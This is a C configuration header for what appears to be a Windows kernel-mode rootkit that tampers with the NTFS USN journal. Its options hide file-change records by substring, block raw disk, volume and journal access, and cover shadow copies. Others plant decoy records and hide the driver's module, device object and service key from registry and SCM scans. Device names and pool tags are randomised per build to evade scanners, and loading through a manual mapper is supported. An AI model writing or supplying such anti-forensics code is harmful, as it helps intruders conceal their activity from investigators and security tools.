// language: C, file: config.h, target: shared build configuration (driver + usermode tools)
// Override any macro on the compiler command line; build.ps1 randomizes the control-device
// token and pool tag per build so every shipped pair (usnshield.sys + usnshield_ctl.exe) is unique.
#ifndef USN_CONFIG_H
#define USN_CONFIG_H

// Control device identity: \Device\UsnSh0x<USN_DEVICE_TOKEN>. The token is numeric so it can be
// passed as -DUSN_DEVICE_TOKEN=0x... without shell quoting games; the name is built at compile time.
#ifndef USN_DEVICE_TOKEN
#define USN_DEVICE_TOKEN 0x7C3E91A4
#endif
#define USN_STR_(x) #x
#define USN_STR(x) USN_STR_(x)
#define USN_WIDEN2_(x) L##x
#define USN_WIDEN_(x) USN_WIDEN2_(x)
#ifndef USN_DEVICE_ID
#define USN_DEVICE_ID   L"UsnSh" USN_WIDEN_(USN_STR(USN_DEVICE_TOKEN))
#endif
#define USN_DEVICE_NAME L"\\Device\\" USN_DEVICE_ID

// Pool tag (ULONG, bytes appear little-endian in pool scanners). Randomized per build.
#ifndef USN_POOL_TAG
#define USN_POOL_TAG 0x486E7355u
#endif

// Open-addressed hash tables (power-of-two slot counts, load capped at 75%).
// 32768 FRN slots + 16384 name slots: 24576 FRNs / 12288 basenames usable before the cap.
#ifndef USN_FRN_SLOTS
#define USN_FRN_SLOTS 32768u
#endif
#ifndef USN_NAME_SLOTS
#define USN_NAME_SLOTS 16384u
#endif

// Upper bounds for the volume scan (HarddiskVolume1..N and HarddiskVolumeShadowCopy1..N).
#ifndef USN_MAX_FILTER_DEVICES
#define USN_MAX_FILTER_DEVICES 224
#endif
// Physical disk devices (Harddisk0..N-1\DR0) get a raw-open blocking filter.
#ifndef USN_DISK_SCAN_MAX
#define USN_DISK_SCAN_MAX 32
#endif
#ifndef USN_LOCK_RAW_DISK
#define USN_LOCK_RAW_DISK 1
#endif
// Deny user-mode volume lock/dismount/journal-delete FSCTLs on filtered volumes.
#ifndef USN_LOCK_VOLUME_ADMIN
#define USN_LOCK_VOLUME_ADMIN 1
#endif
// Force-close pre-existing user-mode raw volume/disk/$J handles at attach/sweep time.
#ifndef USN_SWEEP_HANDLES
#define USN_SWEEP_HANDLES 1
#endif
#ifndef USN_VOLUME_SCAN_MAX
#define USN_VOLUME_SCAN_MAX 128
#endif
#ifndef USN_SHADOW_SCAN_MAX
#define USN_SHADOW_SCAN_MAX 64
#endif

// Attach to VSS snapshot volume devices (HarddiskVolumeShadowCopy*) during a rescan.
#ifndef USN_ATTACH_SHADOW
#define USN_ATTACH_SHADOW 1
#endif
// Post-filter FSCTL_ENUM_USN_DATA alongside FSCTL_READ_USN_JOURNAL.
#ifndef USN_FILTER_ENUM
#define USN_FILTER_ENUM 1
#endif
// Fail DriverEntry when no NTFS/volume device could be attached. Off by default so the driver
// can load early (boot/system service, manual mapper) before NTFS volumes exist; the timer and
// PnP notification attach them as they arrive.
#ifndef USN_REQUIRE_VOLUME
#define USN_REQUIRE_VOLUME 0
#endif
// Background rescan interval in milliseconds for late volumes / VSS snapshots (0 = disabled).
#ifndef USN_AUTO_RESCAN_MS
#define USN_AUTO_RESCAN_MS 100
#endif
#ifndef USN_LOCK_RAW_VOLUME
#define USN_LOCK_RAW_VOLUME 1
#endif
// Deny user-mode opens of the raw $Extend\$UsnJrnl:$J stream (FSCTL reads stay scrubbed).
#ifndef USN_LOCK_RAW_JOURNAL
#define USN_LOCK_RAW_JOURNAL 1
#endif
// Register for volume device-interface arrival notifications to attach new volumes/snapshots immediately.
#ifndef USN_PNP_NOTIFY
#define USN_PNP_NOTIFY 1
#endif
// Substring rules: hide USN records whose basename contains a registered substring (invariant upcase).
#ifndef USN_SUBSTR_SLOTS
#define USN_SUBSTR_SLOTS 32u
#endif
#ifndef USN_SUBSTR_MAX
#define USN_SUBSTR_MAX 64u
#endif

// In-place cover records: harvest benign System32 file FRN/parent/name templates at PASSIVE and
// hide the driver module / control device name when FINALIZE seals the policy.
#ifndef USN_HARVEST_TEMPLATES
#define USN_HARVEST_TEMPLATES 1
#endif
#ifndef USN_HIDE_DRIVER_MODULE
#define USN_HIDE_DRIVER_MODULE 1
#endif
#ifndef USN_HIDE_CONTROL_DEVICE
#define USN_HIDE_CONTROL_DEVICE 1
#endif
// Also unname the DriverObject from \Driver and delete this driver's service key (captured from
// DriverEntry RegistryPath) at FINALIZE, so SCM/registry scans cannot see the installed service.
#ifndef USN_HIDE_DRIVER_OBJECT
#define USN_HIDE_DRIVER_OBJECT 1
#endif
#ifndef USN_HIDE_SERVICE_KEY
#define USN_HIDE_SERVICE_KEY 1
#endif
// Extra USN-layer FSCTLs scrubbed/blocked alongside FSCTL_READ_USN_JOURNAL / ENUM_USN_DATA.
#ifndef USN_FILTER_UNPRIV_JOURNAL
#define USN_FILTER_UNPRIV_JOURNAL 1
#endif
#ifndef USN_FILTER_FILE_USN_DATA
#define USN_FILTER_FILE_USN_DATA 1
#endif
#ifndef USN_FILTER_MFT_RECORD
#define USN_FILTER_MFT_RECORD 1
#endif

#endif
